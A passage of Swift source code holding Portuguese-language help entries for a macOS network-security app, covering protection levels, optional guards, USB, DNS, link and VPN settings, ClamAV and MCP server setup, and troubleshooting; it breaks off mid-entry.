    private static func settingsPtPT() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "set_trusted_networks",
                title: "Redes registadas e níveis de proteção por rede",
                summary: "Registe a rede atual como Casa, Trabalho, Partilha de ligação, etc., e defina o nível de proteção de cada rede (Confiável / Proteção padrão / Bloqueio máximo).",
                details: """
                • Registar: Registar rede atual → Registar como «Casa» (Confiável) / Registar como «Trabalho» (nível de proteção da rede: proteção padrão) / Registar como «Partilha de ligação» (nível de proteção da rede: proteção padrão) / Registar com nome personalizado…. As redes são identificadas pelo endereço MAC da gateway.
                • Mudar de nível: escolha a rede em «Rede atual: …» ou «Redes registadas (n)» e escolha 🟢 / 🟡 / 🔴.
                • Mudar o nome ou remover: Mudar o nome…, Cancelar registo, ou Eliminar.
                """,
                recommendation: "Casa como 🟢 Confiável e Trabalho ou Partilha de ligação como 🟡 Proteção padrão funcionam bem. É mais seguro deixar um Wi-Fi de escritório partilhado por registar, mantendo-o em Bloqueio máximo."
            ),
            LocalizedEntry(
                id: "set_away_default_level",
                title: "Proteção predefinida em viagem (nível para redes não registadas)",
                summary: "Escolhe o nível de proteção aplicado automaticamente quando entra numa rede que não registou. Inicialmente 🔴 Bloqueio máximo.",
                details: """
                • Definição: «Proteção predefinida em viagem: …» no menu, depois 🟢 Confiável / 🟡 Proteção padrão / 🔴 Bloqueio máximo.
                • Afeta também funcionalidades condicionadas a estar numa rede não fiável, como a Proteção contra ameaças DNS (apenas em viagem), a ligação automática de VPN, a fixação ARP/NDP da gateway, e a desativação automática do Bluetooth.
                """,
                recommendation: "Se não usar serviços de partilha nem AirDrop em viagem, recomenda-se vivamente deixá-lo em Bloqueio máximo."
            ),
            LocalizedEntry(
                id: "set_manual_override",
                title: "Substituição manual e proteção contra esquecer de repor",
                summary: "Define temporariamente um nível de proteção à mão durante uma duração escolhida. Volta à deteção automática quando o tempo termina ou a rede muda, para que não se esqueça de repor a proteção.",
                details: """
                • Definição: Substituição manual → um nível (🟢 / 🟡 / 🔴) → uma duração.
                • Durações: Até desligar da rede (Recomendado), Durante 1 hora, Durante 4 horas, Até ser desativado manualmente.
                • Limpar: Substituição manual → Voltar à deteção automática, ou «🔄 Limpar substituição manual (Auto)» no topo do menu.
                • Libertar uma contenção Air-Gap também limpa qualquer substituição manual.
                """,
                recommendation: "Ao aliviar temporariamente a proteção para uma apresentação ou trabalho de desenvolvimento, use Até desligar da rede ou Durante 1 hora para nunca ficar desprotegido em viagem."
            ),
            LocalizedEntry(
                id: "set_pro_default_guards",
                title: "Proteções ativadas automaticamente com a Pro, e proteções opcionais",
                summary: "Na primeira ativação de uma licença Pro, as proteções de defesa autónoma que sobretudo notificam, geram poucos falsos alarmes e não precisam de permissões nem de configuração adicionais são ativadas automaticamente. O que possa atrapalhar a utilização normal, ou que exija permissões, configuração ou comunicação externa adicionais, continua opcional. Depois disso, a escolha de ativar/desativar que fizer para cada proteção é respeitada.",
                details: """
                • Ativadas automaticamente (uma vez, na primeira ativação da Pro): bloqueio automático de portas de escuta desconhecidas, deteção de varrimento de portas de entrada (incluindo o bloqueio automático de 10 minutos da origem do varrimento), deteção de força bruta SSH (só atua com o início de sessão remoto ativado), deteção de ransomware através de ficheiros-isco e por entropia, honeytokens de credenciais, bloqueio automático ao detetar ARP spoofing, corte automático da rede ao detetar malware pelo XProtect, auditoria periódica de registos, monitorização de adulteração de ficheiros críticos do sistema, monitorização de adulteração de lockfiles de dependências, deteção de shell reverso e monitorização de alterações às definições de rede. Ao ativar os cortes de ARP e XProtect, surge um aviso único a explicar.
                • Ativas por predefinição com a Pro: Proteção Web e E-mail, monitorização de registos de início automático (LaunchAgent/Daemon), Proteção contra ameaças DNS (aplicada apenas em redes fora de casa) e Proteção de links (bloqueio automático de sites claramente fraudulentos).
                • Desligadas por predefinição (opcionais): bloqueio automático ClickFix, deteção de riscos do Docker, proteção física da porta BadUSB, bloqueio automático de armazenamento USB, fixação ARP/NDP da gateway, desativação automática do Bluetooth, registo de execução de processos, monitorização de acesso às credenciais do navegador, túnel VPN, emparelhamento do Sensor, verificação ativa de vulnerabilidades e verificação de assinaturas npm. Cada uma pode interromper a utilização normal (corte da rede, dispositivos de entrada, unidades externas, áudio), precisa de uma permissão ou instalação adicional (Acesso Total ao Disco, Acessibilidade, blueutil), exige definições próprias, como uma lista de permissões, ou contacta um servidor externo. O fornecedor da Proteção contra ameaças DNS é uma escolha sua.
                • Ativa por predefinição mesmo na edição gratuita: proteção da área de transferência (chaves de API e comandos ClickFix).
                • As proteções adicionadas em versões posteriores recebem o seu próprio valor predefinido, uma única vez, para os utilizadores Pro existentes. Uma proteção que desligar continua desligada, mesmo que a licença seja ativada de novo. Se a licença for removida, as proteções exclusivas da Pro são desligadas, e as que estavam ligadas voltam a ficar ligadas por predefinição na próxima ativação da Pro.
                • Marcas do menu: ✅ significa que a definição está ativa e a proteção funciona. 🟡 significa que funciona só em parte (assistente não ligado, extensão do sistema a aguardar aprovação, ficheiros ilegíveis). ⚠️ significa que a definição está ativa mas a proteção não funciona (Pro inativo, assistente não ligado, entrada ilegível, nada para vigiar, nenhuma isca colocada). O motivo aparece entre parênteses retos no fim do item e na sua dica. O mesmo estado é liveState e liveStateReason em `get_guard_status`.
                • Quando a licença não pode ser verificada no arranque: se a licença guardada não for válida (Pro expirado, emitido para outro Mac, assinatura inválida), pouco depois do arranque uma notificação nomeia as proteções que continuam ativas mas paradas. Logo após ativar o Pro pela primeira vez, uma notificação indica também o que ficou ativo, o que ativa você e o que ainda não funciona (aprovação do assistente, da extensão do sistema, acesso total ao disco, registo de pastas a vigiar).
                • Autovigilância (reinício após falha): desativada por predefinição. Se aceitar no item de menu «Autovigilância…», o pequeno programa de vigilância incluído na app é registado como item de início de sessão (pode ser preciso aprová-lo nas Definições do Sistema). O seu estado aparece no menu e em `get_detection_coverage` (liveState e liveStateReason de T1685). Desativa-se no mesmo item e a desinstalação também a remove. Depois de ativado, o vigilante começa logo a funcionar. Se for necessária aprovação nas Definições do Sistema, funciona depois de aprovar.
                • Quando as notificações do macOS não estão permitidas, ou o estilo é «Nenhum», os avisos não aparecem no ecrã (continuam no histórico de notificações). Aparece uma linha «As notificações não estão permitidas…» no topo do menu e uma faixa nas janelas de diagnóstico e histórico de notificações. O guia do primeiro arranque tem também uma página sobre notificações e as permissões necessárias mais tarde (acesso total ao disco, extensão do sistema, acessibilidade, serviços de localização).
                """,
                recommendation: "Depois de ativar a Pro, verifique as marcas ✅ no menu. Deixe desligadas as proteções que não se adequem à sua utilização (por exemplo, o Docker se não o usar), e ative o que precisar (por exemplo, a VPN se usar frequentemente Wi-Fi público)."
            ),
            LocalizedEntry(
                id: "set_usb_whitelist",
                title: "Definições de proteção USB / BadUSB (lista de permissões de teclados e permissões de armazenamento) (Pro)",
                summary: "Faça a gestão de teclados de confiança e dispositivos de armazenamento USB de trabalho em listas de permissões, e defina a permissão de armazenamento como Só de leitura ou «Leitura e escrita».",
                details: """
                • Abrir: «Monitor de portas e dispositivos» → «Definições de proteção USB / BadUSB…».
                • Teclados: são adicionados quando escolhe «Confiar e permitir» na janela de aprovação; podem ser removidos aqui.
                • Armazenamento: é adicionado quando escolhe «Permitir leitura/escrita» ou «Permitir só de leitura» na caixa de diálogo de ligação; pode mudar a permissão ou removê-lo aqui. Se alterar um dispositivo que não esteja ligado, desligue-o e volte a ligá-lo para que a alteração se aplique.
                • A verificação do ClamAV na ligação também é executada para os dispositivos permitidos. É executada em segundo plano e o dispositivo pode ser usado entretanto.
                """,
                recommendation: "Em Macs que lidam com dados sensíveis, registar o armazenamento como Só de leitura reduz consideravelmente o risco de fugas de dados."
            ),
            LocalizedEntry(
                id: "set_watched_folders",
                title: "Pastas monitorizadas pela Proteção Web e E-mail (Pro)",
                summary: "Adicione, remova ou reponha as pastas monitorizadas pela proteção de descargas (vigilância FSEvents e verificações automáticas).",
                details: """
                • Pastas predefinidas: `~/Downloads`, `~/Desktop`, `~/Documents`, e a pasta de descargas do Mail.
                • Editar: «Proteção Web e E-mail (Verificação automática de descargas) (Pro)» → «📁 Pastas monitorizadas» → «⚙️ Editar pastas monitorizadas…».
                • Repor: «🔄 Repor predefinição».
                • O histórico de verificações recente (até 5 mostradas) e «Limpar histórico de verificações» estão no mesmo menu.
                """,
                recommendation: "Se mudou o local onde o seu navegador ou as suas apps de chat guardam ficheiros, certifique-se de adicionar essa pasta."
            ),
            LocalizedEntry(
                id: "set_dns_policy",
                title: "Fornecedor e política da Proteção contra ameaças DNS (Pro)",
                summary: "Escolha o fornecedor DNS seguro que bloqueia domínios maliciosos, e quando se aplica (apenas em viagem / sempre).",
                details: """
                • Definição: «Proteção contra ameaças DNS (Bloquear malware e C2) (Pro)» → «Fornecedor: …» e «⚙️ Política de aplicação».
                • Fornecedores: Quad9 (Bloqueio automático de malware e C2) / Cloudflare Security (1.1.1.2) / AdGuard DNS (Bloquear ameaças e anúncios) / CleanBrowsing (Filtro de segurança).
                • Política: «Apenas em Wi-Fi não fidedigno fora de casa (recomendado)» ou «Sempre ativo em todas as redes (incluindo redes fidedignas)». Com a opção apenas em viagem, as definições DNS originais são restauradas em redes fidedignas.
                • O item de estado no menu abre as definições de rede para que possa confirmar o que está aplicado.
                """,
                recommendation: "Para a maioria das pessoas, o Quad9 com a política reservada a fora de casa é uma boa escolha. Evite a política sempre ativa se precisar de DNS interno da empresa."
            ),
            LocalizedEntry(
                id: "set_link_guard_modes",
                title: "Modo, atualização automática, extensão do sistema e permissão temporária da Proteção de links (Pro)",
                summary: "Configure o modo da Proteção de links, a atualização automática da lista de ameaças, o estado de aprovação da extensão do sistema, e a forma de permitir sites bloqueados por engano.",
                details: """
                • Modo: «Proteção de links (deteção de ligações de phishing) (Pro)» → «Desligado», «Perguntar primeiro (bloquear sem resposta)», ou «Bloquear automaticamente sites de phishing evidentes (recomendado)». O modo Aviso só funciona quando a extensão do sistema está ativa.
                • Atualização automática: clique em «Atualização automática: ligada (apenas receção)» para a desligar. Continua a funcionar com os dados incluídos e a deteção de homógrafos. A versão da lista e o número de domínios são mostrados no menu.
                • Ponto de imposição: «Imposição: extensão do sistema (compatível com DoH)», «Imposição: alternativa via hosts», «A ativar a extensão do sistema…», ou um erro da extensão do sistema. Enquanto a aprovação está pendente, surge «Aprovar a extensão do sistema (abrir Definições do Sistema)…».
                • Permitir/bloquear: «Permitir uma vez (5 min)» numa notificação de bloqueio e «Permitir» no painel de aviso permitem o site cada um durante 5 minutos, e a permissão termina a tempo mesmo que a app seja fechada e reaberta. «Bloquear» no painel de aviso é memorizado.
                """,
                recommendation: "Aprove a extensão do sistema e use o bloqueio automático com a atualização automática ligada para a proteção mais eficaz."
            ),
            LocalizedEntry(
                id: "set_vpn_backend",
                title: "Definições de backend do túnel VPN (WireGuard / Tailscale) (Pro)",
                summary: "Escolha o backend do túnel VPN, importe uma configuração WireGuard, selecione um nó de saída do Tailscale, e configure o kill switch.",
                details: """
                • Abrir: «Monitor de portas e dispositivos» → «Túnel VPN (anti-MITM em redes não fiáveis) (Pro)» → «Backend».
                • WireGuard: «Importar configuração WireGuard (.conf)…» → «Ligação automática em redes não fiáveis». Também «Ligar agora», «Desligar» e «Remover configuração». O estado mostra, por exemplo, «🟢 Ligado (último handshake há N s)», e o kill switch está sempre ativo. Se faltar `wireguard-tools`, surgem instruções de instalação.
                • Tailscale: escolha um nó em «Exit-Node» («(nenhum — proteção desligada)» para o desativar). Também «Atualizar candidatos» e «Atualizar estado». «Kill-switch: ligado (HTTPS e DNS não são bloqueados)» é opcional e está desligado por predefinição. O HTTPS (porta 443), o DNS, o DHCP, o ping e o UDP usado pelo Tailscale não são bloqueados.
                • Exemplos de linhas de estado: «⚪️ Sem ligação (escolha «Ligar agora»)», «🟡 O nó de saída selecionado está offline».
                """,
                recommendation: "Se já usa Tailscale, escolha Tailscale; caso contrário, a configuração WireGuard do seu fornecedor de VPN é a opção mais simples."
            ),
            LocalizedEntry(
                id: "set_language",
                title: "Idioma de visualização (respostas da app e do MCP)",
                summary: "O RoamSwitch pode ser apresentado em 10 idiomas (日本語, English, 简体中文, 繁體中文, 한국어, Deutsch, Français, Español, Italiano, Português). As respostas do servidor MCP e esta base de conhecimento usam o mesmo idioma.",
                details: """
                • Definição: escolha no menu em «Idioma / Language». «Seguir definições do sistema» usa o idioma preferido do macOS.
                • MCP: o servidor MCP lê o idioma escolhido na app. Se seguir o sistema e o idioma do sistema não for suportado, responde em inglês.
                • A ferramenta `get_app_help` aceita um argumento `language` para escolher o idioma de resposta em cada chamada. As pesquisas encontram correspondências de palavras-chave em qualquer idioma.
                """,
                recommendation: "Para falar com o seu assistente de IA num idioma diferente do da app, use o argumento `language` de `get_app_help`."
            ),
        ]
    }

    // MARK: - Troubleshooting: setup

    private static func troubleshootingPtPTSetup() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_free_vs_pro",
                title: "Diferença entre a edição gratuita e a versão Pro vitalícia",
                summary: "A edição gratuita inclui, sem limite de tempo, a comutação automática de proteção baseada na rede, a auditoria de segurança, e um conjunto de ferramentas de verificação manual. A Pro desbloqueia a contenção automática, as defesas em tempo real e os avisos de patrulha.",
                details: """
                [Gratuito]
                • Comutação automática do filtro de pacotes PF de 3 níveis por rede, com ligações de entrada de partilha recusadas e AirDrop parado, ambos restaurados automaticamente
                • Auditoria de segurança do Mac, estado do XProtect, e verificação de segurança de ficheiro/app
                • Listas de portas expostas e dispositivos USB
                • Verificação de segurança de links, auditoria manual de fugas de segredos/chaves de API, proteção da área de transferência
                • Verificação de CVE de pacotes, verificação ativa de vulnerabilidades, Auditoria de registos de segurança do Mac, histórico de notificações
                • Verificações manuais com o ClamAV e gestão de quarentena
                • Integração do servidor MCP
                [Pro vitalícia (compra única 2.980 ¥ / 19,99 $, até 2 Macs)]
                • Deteção de ransomware através de ficheiros-isco com Air-Gap, corte automático ligado ao XProtect, defesa ClickFix
                • Bloqueio automático de portas de escuta desconhecidas, isolamento de servidores de desenvolvimento
                • Bloqueio automático de falsificação de ARP, fixação ARP/NDP da gateway, túnel VPN (WireGuard / Tailscale), avisos de gémeo maligno
                • Proteção de teclado BadUSB, bloqueio automático de armazenamento USB
                • Proteção Web e E-mail (verificação automática, quarentena, avisos Pickle), Proteção contra ameaças DNS, Proteção de links
                • Monitorização de registos de início automático, deteção de riscos do Docker, monitorização de adulteração de ficheiros críticos, auditoria periódica de registos
                • Desativação automática do Bluetooth, notificações de ameaça em tempo real, avisos de patrulha, atualizações de definições e verificações agendadas, exportação CSV de registos
                """,
                recommendation: "Escolha a Pro se precisar de contenção automática, defesa em tempo real e monitorização em segundo plano."
            ),
            LocalizedEntry(
                id: "faq_homebrew_clamav",
                title: "Configurar o ClamAV (verificação de vírus) e o Homebrew",
                summary: "A verificação de vírus usa o ClamAV, um software open source instalável com o Homebrew. Sem ele, a integração com o XProtect e todas as funcionalidades próprias do RoamSwitch continuam a funcionar.",
                details: """
                • Homebrew: o gestor de pacotes para macOS (https://brew.sh/).
                • Passos:
                  1. Execute no Terminal o comando oficial de instalação do Homebrew (indicado em https://brew.sh/).
                  2. Execute `brew install clamav`. «📥 Instalar ClamAV através do Homebrew…» no menu também abre instruções.
                  3. Escolha «🛡️ ClamAV (Antivírus gratuito)» → «🔄 Atualizar base de vírus agora».
                • Ativados pelo ClamAV: verificação rápida (Transferências/Secretária), verificação de pasta, verificações na Proteção Web e E-mail e no armazenamento USB, e a verificação agendada da patrulha.
                • Sem o ClamAV: a filtragem de pacotes, a monitorização de portas, a análise de links, a verificação de assinatura estática e mais continuam a funcionar.
                """,
                recommendation: "Instale o Homebrew e o ClamAV se quiser que as descargas e o armazenamento USB sejam verificados automaticamente."
            ),
            LocalizedEntry(
                id: "faq_blueutil_setup",
                title: "Desativação automática do Bluetooth (Pro) e configuração do blueutil",
                summary: "Desativar automaticamente o Bluetooth em viagem requer a ferramenta open source `blueutil`.",
                details: """
                • Contexto: o macOS não oferece uma API pública para as apps ligarem/desligarem a alimentação do Bluetooth, pelo que é usada a ferramenta de linha de comandos `blueutil`.
                • Passos:
                  1. Execute `brew install blueutil` no Terminal (ou use «📥 Instalar o blueutil através do Homebrew…» no menu).
                  2. Ative «Monitor de portas e dispositivos» → «Desativação automática do Bluetooth em redes não fiáveis (Pro)».
                • Se não estiver instalado: nada mais é afetado, e o menu mostra «🔵 Desativação automática do Bluetooth (não instalado)».
                """,
                recommendation: "Para evitar o rastreio por rádio e as vulnerabilidades do Bluetooth em Wi-Fi público, execute `brew install blueutil` e ative-a."
            ),
            LocalizedEntry(
                id: "faq_helper_troubleshooting",
                title: "O que fazer quando aparece «⚠️ Auxiliar não ligado»",
                summary: "Passos de recuperação quando o RoamSwitch não consegue comunicar com a ferramenta auxiliar privilegiada (RoamSwitchHelper).",
                details: """
                1. Escolha «⚠️ Aprovar o auxiliar…» no menu e siga os passos mostrados.
                2. Abra Definições do Sistema → Geral → Início de sessão e extensões e assegure-se de que o RoamSwitchHelper está ativo em Permitir em segundo plano.
                3. Assegure-se de que o RoamSwitch está na pasta Aplicações (faq_install_location).
                4. Prima «Repetir o registo do auxiliar» na janela de boas-vindas.
                5. Se continuar a falhar, execute `sudo killall RoamSwitchHelper` no Terminal para reiniciar o auxiliar (o launchd volta a lançá-lo automaticamente), depois reinicie o RoamSwitch.
                """,
                recommendation: "Se o auxiliar deixar de responder logo após uma atualização do macOS, verifique primeiro o interruptor de Início de sessão e extensões e, depois, tente `sudo killall RoamSwitchHelper`."
            ),
            LocalizedEntry(
                id: "faq_install_location",
                title: "Localização da app (iniciada fora da pasta Aplicações)",
                summary: "O macOS não regista o auxiliar privilegiado para uma app que esteja fora da pasta Aplicações, pelo que o RoamSwitch deve ficar em `/Applications` ou `~/Applications` e ser iniciado a partir daí.",
                details: """
                • Localizações que não permitem o registo: Transferências ou Secretária, execução a partir de uma imagem de disco (.dmg) ainda montada, ou quando o Gatekeeper App Translocation moveu a app para uma localização temporária só de leitura.
                • Orientação: as boas-vindas verificam a localização no arranque e propõem «Mover para Aplicações e reiniciar» ou «Abrir Aplicações no Finder».
                • Depois de mover: prima «Verificar novamente» ou reinicie, e depois aprove o auxiliar.
                """,
                recommendation: "Arraste o RoamSwitch da imagem de disco para a pasta Aplicações e inicie-o a partir daí."
            ),
            LocalizedEntry(
                id: "faq_system_extension_approval",
                title: "Aprovar a extensão do sistema da Proteção de links",
                summary: "Para que a Proteção de links funcione da melhor forma (compatível com DoH, modo Aviso), a extensão do sistema de filtragem de conteúdo tem de ser aprovada. Até lá, usa a alternativa via /etc/hosts.",
                details: """
                • Passos: «Proteção de links (deteção de ligações de phishing) (Pro)» → «Aprovar a extensão do sistema (abrir Definições do Sistema)…» → Definições do Sistema → Geral → Início de sessão e extensões, depois permita a extensão de rede do RoamSwitch.
                • Após a aprovação: o menu mostra «Imposição: extensão do sistema (compatível com DoH)».
                • Se aparecer um erro da extensão do sistema: assegure-se de que a app está na pasta Aplicações, depois volte a selecionar um modo da Proteção de links para tentar novamente.
                • Este método não requer revisão da App Store nem pedido de permissão adicional (assinada com Developer ID e notarizada).
                • Se se esqueceu de aprovar: após 10 minutos de espera recebe uma notificação e o item Proteção de links do menu mostra 🟡. Pode abrir o ecrã a qualquer momento em «Aprovar a extensão do sistema (abrir Definições do Sistema)…» no menu. Até ser aprovada, atua apenas a lista de /etc/hosts.
                """,
                recommendation: "Aprove a extensão do sistema para que a proteção se mantenha mesmo quando o seu navegador usa DNS sobre HTTPS."
            ),
            LocalizedEntry(
                id: "faq_mcp_setup",
                title: "Configurar o servidor MCP (Claude Desktop, Claude Code e outros)",
                summary: "Como registar o servidor MCP incluído no RoamSwitch num cliente de IA compatível com MCP.",
                details: """
                • Caminho do binário: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Claude Desktop: adicione o caminho do binário como `command` em `mcpServers` em `~/Library/Application Support/Claude/claude_desktop_config.json`.
                • Claude Code: `claude mcp add roamswitch /Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Outros clientes (Codex CLI e mais): https://roamswitch.com/mcp-setup.html
                • Idioma de resposta: segue a definição «Idioma / Language» da app. `get_app_help` aceita um argumento `language` por chamada.
                • A comunicação com o servidor MCP é feita apenas por stdio local. As ferramentas MCP que contactam um anfitrião externo são `run_npm_audit_signatures` (registo npm), apenas Pro e opcional, e `audit_url_safety` depois de ativadas as suas verificações de rede (pedidos HEAD ao longo dos redirecionamentos de uma ligação e consultas DNS para um endereço de e-mail; desativadas por predefinição). `run_active_vuln_scan` sonda 127.0.0.1, e `get_exposed_ports` envia um HTTP GET para 127.0.0.1 por cada porta exposta para ler os cabeçalhos. As ferramentas de diagnóstico podem enviar um ping ICMP ao gateway predefinido da rede local para descobrir o respetivo endereço MAC.
                """,
                recommendation: "Depois de registado, peça à sua IA algo como «Verifica o estado de segurança do meu Mac com o RoamSwitch» e ela explicar-lhe-á os resultados da auditoria."
            ),
        ]
    }

    // MARK: - Troubleshooting: operation

    private static func troubleshootingPtPTOperation() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_network_cut_off",
                title: "A internet deixou subitamente de funcionar (contenção Air-Gap / nível de proteção)",
                summary: "O Air-Gap de emergência ou o Bloqueio máximo do RoamSwitch podem estar a impedir o tráfego. Como encontrar a causa e libertá-lo.",
                details: """
                • Verificar: procure uma janela de emergência, e verifique o histórico de notificações à procura de alertas como DEFESA AUTOMÁTICA CRÍTICA, XProtect, falsificação de ARP, ou execução de comandos suspeitos. O Wi-Fi também pode ter sido desligado.
                • Libertar: use o botão de libertação na janela de emergência ou na notificação. A rede e o Wi-Fi voltam.
                • Restauro automático: nos disparadores de baixa confiança (como o ClickFix), a rede de segurança do auxiliar restaura a rede em 10 minutos mesmo sem libertar. Nos de alta confiança (ficheiro isco de ransomware, deteção do XProtect) a rede não volta a abrir sozinha: após até 1 hora passa para o modo degradado até a libertar a partir da janela de emergência ou da notificação. O mesmo se aplica após fechar a app, uma falha ou um reinício.
                • Logo após o arranque: o tráfego pode estar limitado pela porta de arranque até 90 segundos.
                • Outras causas: o Bloqueio máximo bloqueia o tráfego de entrada mas não impede a utilização normal de saída, como navegar na web. Verifique também o kill switch da VPN (enquanto o túnel está inativo), o resolvedor da Proteção contra ameaças DNS, e os bloqueios da Proteção de links.
                """,
                recommendation: "Quando a contenção for acionada, leia a notificação que a desencadeou e liberte-a assim que confirmar que é seguro. Se uma proteção se ativar frequentemente por engano, pode desligá-la individualmente a partir do menu."
            ),
            LocalizedEntry(
                id: "faq_quarantine_false_positive",
                title: "Restaurar uma descarga colocada em quarentena por engano",
                summary: "Como restaurar o seu próprio script ou binário de desenvolvimento colocado em quarentena como falso positivo, e excluí-lo das verificações.",
                details: """
                1. Abra Proteção contra malware → «📦 Gerir ficheiros em quarentena…».
                2. Selecione o ficheiro entre os ficheiros em quarentena (são mostrados o caminho original, o nome da ameaça e o momento da quarentena).
                3. Para um falso positivo certo, prima «Excluir e restaurar»: volta ao local original e esse caminho é excluído de verificações futuras. Para restaurar apenas uma vez, prima «Restaurar».
                4. Para anular uma exclusão, prima «Remover exclusão» na lista «Caminhos excluídos das análises», na mesma janela.
                5. Para deixar de monitorizar uma pasta inteira, ajuste «⚙️ Editar pastas monitorizadas…» em Proteção Web e E-mail.
                """,
                recommendation: "Se não tiver a certeza de que um ficheiro é seguro, não o restaure; escolha Eliminar permanentemente."
            ),
            LocalizedEntry(
                id: "faq_eicar_test",
                title: "Coloquei um ficheiro de teste EICAR mas não recebi nenhuma notificação",
                summary: "É intencional. A assinatura de teste EICAR é um teste inofensivo, pelo que não aparece nenhum aviso e nada é colocado em quarentena. A deteção é registada no histórico de notificações.",
                details: """
                • Como confirmar: verifique em «Auditoria de segurança Mac» → «🔔 Histórico de notificações…» se aparece «🧪 Assinatura de teste EICAR detetada (inofensiva)».
                • O ficheiro: permanece onde está.
                • Para testar o caminho de aviso real: use, na parte inferior de Proteção contra malware, «Simulação de defesa contra ransomware», «Simulação de Air-Gap por deteção de malware» e «Simulação de deteção de riscos do Docker».
                """,
                recommendation: "Elimine o ficheiro EICAR quando terminar os testes."
            ),
            LocalizedEntry(
                id: "faq_dev_server_blocked",
                title: "O meu servidor de desenvolvimento ou a minha app de receção LAN não é acessível a partir de outros dispositivos",
                summary: "O bloqueio automático de portas de escuta desconhecidas pode estar a bloquear um programa que acabou de começar a expor uma porta. Continua acessível a partir do próprio Mac.",
                details: """
                • Verificar: procure no histórico de notificações «Porta de escuta desconhecida bloqueada automaticamente».
                • Permitir: use o botão «Permitir» da notificação, ou «Portas expostas publicamente» → a porta → o ecrã de auditoria de portas. Permiti-la aplica-se de forma permanente, por executável.
                • Em contraste com o isolamento manual: uma porta que isolou você mesmo com «Isolar porta» é restaurada com «Remover isolamento» no ecrã de auditoria de portas.
                • Nível de proteção: numa rede com Bloqueio máximo, a firewall bloqueia completamente as ligações de entrada. Para permitir acesso a partir da LAN, registe essa rede e defina-a como Proteção padrão ou Confiável.
                """,
                recommendation: "Permita uma vez as apps de receção LAN que usa regularmente, como o LocalSend ou o Syncthing, e não voltarão a ser bloqueadas."
            ),
            LocalizedEntry(
                id: "faq_link_guard_false_block",
                title: "A Proteção de links bloqueia um site legítimo / mantém uma ligação em espera",
                summary: "O que fazer quando a Proteção de links bloqueia um site por engano ou o mantém em espera no modo Aviso.",
                details: """
                • Permitir temporariamente: «Permitir uma vez (5 min)» na notificação de bloqueio, ou «Permitir» no painel de aviso. Ambos duram 5 minutos.
                • Escolha memorizada: só «Bloquear» no painel de aviso é memorizado. «Permitir» dura 5 minutos.
                • Uma ligação em espera bloqueou-se sozinha: o modo Aviso bloqueia se não houver resposta em cerca de 8 segundos (falha de forma fechada). Esse resultado não é guardado em cache, pelo que recarregar a página voltará a perguntar.
                • Não vê a notificação: com o estilo de notificação em faixa, os botões podem ficar ocultos, pelo que também surge um painel em primeiro plano. Durante o modo Não incomodar, verifique o histórico de notificações.
                • Desligar temporariamente: mude o modo para «Desligado». «Perguntar primeiro (bloquear sem resposta)» continua a reter as ligações correspondentes, por isso não desativa a função.
                """,
                recommendation: "Se uma ferramenta de trabalho for bloqueada repetidamente, verifique se o domínio não tem erros de escrita nem semelhanças suspeitas antes de o permitir."
            ),
            LocalizedEntry(
                id: "faq_keyboard_blocked",
                title: "O meu teclado externo não escreve (proteção BadUSB)",
                summary: "A proteção física da porta contra BadUSB está a bloquear a entrada de um teclado fora da lista de permissões até o aprovar.",
                details: """
                • Aprovar: clique em «Confiar e permitir» na janela «⚠️ Dispositivo USB / teclado desconhecido detetado» (use o teclado incorporado ou o trackpad).
                • Não encontra a janela: desligue e volte a ligar o dispositivo para que reapareça.
                • Docas e comutadores KVM: os dispositivos com função de teclado incorporada também estão cobertos. Permita-os se forem seus.
                • Permissão de Acessibilidade: o bloqueio alternativo usado quando o dispositivo não pode ser tomado de forma exclusiva depende da permissão de Acessibilidade.
                • Revogar: remova-o em «Definições de proteção USB / BadUSB…».
                """,
                recommendation: "Não permita um dispositivo que tenha acionado o aviso de digitação guionizada; desligue-o."
            ),
            LocalizedEntry(
                id: "faq_vpn_troubleshooting",
                title: "O túnel VPN não liga / não passa tráfego",
                summary: "O que verificar quando o backend WireGuard ou Tailscale não funciona.",
                details: """
                • WireGuard: confirme que `brew install wireguard-tools` está instalado e que foi importada uma `.conf`. Se o estado mostrar «🟡 Sem resposta (último handshake …)», verifique o servidor VPN e as chaves e o ponto final da configuração. O kill switch está ativo, pelo que nada passa até o túnel estar estabelecido.
                • Tailscale: confirme que a CLI está instalada e com sessão iniciada (caso contrário, o menu da VPN mostra o motivo e o que fazer) e que um nó de saída está selecionado. Se aparecer «O nó de saída selecionado está offline», escolha outro.
                • Tailscale da App Store: o nó de saída não pode ser definido a partir de fora da app, escolha-o na app Tailscale.
                • Kill switch do Tailscale: em algumas redes pode interferir com a conetividade do próprio Tailscale; desligue-o se não conseguir ligar-se.
                • Desligar-se automaticamente em redes fidedignas é o comportamento esperado.
                """,
                recommendation: "Comece pela linha de estado no menu: o handshake para o WireGuard, o estado do nó de saída para o Tailscale."
            ),
            LocalizedEntry(
                id: "faq_log_audit_repeated_alerts",
                title: "As notificações da auditoria de registos não param de chegar",
                summary: "As notificações do mesmo tipo continuam porque continuam a aparecer linhas desse tipo. As anomalias estatísticas cujo tipo não é possível determinar não são notificadas.",
                details: """
                • Quando um tipo continua: a linha da frequência anterior mostra a diferença em relação ao habitual. A frequência anterior é aprendida em 3 verificações.
                • O que não é notificado: os novos padrões e picos de frequência cujo tipo não é possível determinar. Aparecem no histórico de notificações como «Auditoria de registos: novos padrões sem classificação: N».
                • Causas comuns: palavras-passe de sudo ou de início de sessão mal escritas, tentativas de palavra-passe por SSH vindas de fora, falhas de apps após uma atualização.
                • Para parar: desative «Auditoria periódica de registos (Pro)» no menu (a auditoria manual continua disponível).
                """,
                recommendation: "Se as falhas de início de sessão SSH continuarem e não precisar do início de sessão remoto, desative-o em Definições do Sistema > Geral > Partilha."
            ),
            LocalizedEntry(
                id: "faq_zero_telemetry",
                title: "Design de privacidade Zero Telemetry",
                summary: "O RoamSwitch e o seu servidor MCP nunca enviam resultados de auditoria, URL, informações de portas, registos ou conteúdo de ficheiros para servidores externos. O único tráfego de rede são as exceções explícitas seguintes.",
                details: """
                • Totalmente local: a auditoria de segurança, a monitorização de portas, a análise de links, a auditoria de segredos, a auditoria de registos, a verificação antivírus e a comunicação MCP permanecem todas no dispositivo.
                • Exceções:
                  - A ativação e desativação de licença (apenas quando age) e a abertura da página de compra
                  - As verificações de atualização da app (Sparkle)
                  - As atualizações das definições do ClamAV (`freshclam`)
